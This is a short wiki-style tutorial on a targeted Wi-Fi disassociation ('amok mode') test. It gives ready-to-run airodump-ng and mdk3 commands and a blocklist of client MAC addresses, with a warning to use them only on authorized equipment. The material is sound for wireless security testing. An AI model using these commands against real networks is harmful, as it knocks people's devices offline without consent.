---
description: Test targeted wireless disassociation behavior in an authorized lab.
icon: link-slash
---

# Disassociation Amok Mode Attack

This is a targeted disassociation test. Use allowlists or blocklists to define the client stations included in the authorized test.

{% hint style="warning" %}
Run this test only against equipment you own or are authorized to assess. Disassociation frames interrupt wireless client connectivity.
{% endhint %}

### Capture the target network

Start Airodump-ng on the target channel and access point:

{% code overflow="wrap" %}
```bash
airodump-ng --channel 4 -w CAPTURE --bssid 70:4F:57:CA:D9:73 wlan0mon
```
{% endcode %}

### Create the client blocklist

In a separate terminal, create a `blacklist` file. Add the station MAC addresses to include:

{% code overflow="wrap" %}
```bash
46:E9:89:14:07:36
48:A4:72:04:F3:4E
```
{% endcode %}

### Run the authorized test

Use `mdk3` with the blocklist on channel 4:

{% code overflow="wrap" %}
```bash
mdk3 wlan0mon d -w blacklist -c 4
```
{% endcode %}

The tool sends disassociation frames repeatedly. The listed devices may disconnect about every three seconds.

<figure><img src="../../.gitbook/assets/{6307894A-F562-4162-B494-2B6745347056}.png" alt=""><figcaption></figcaption></figure>
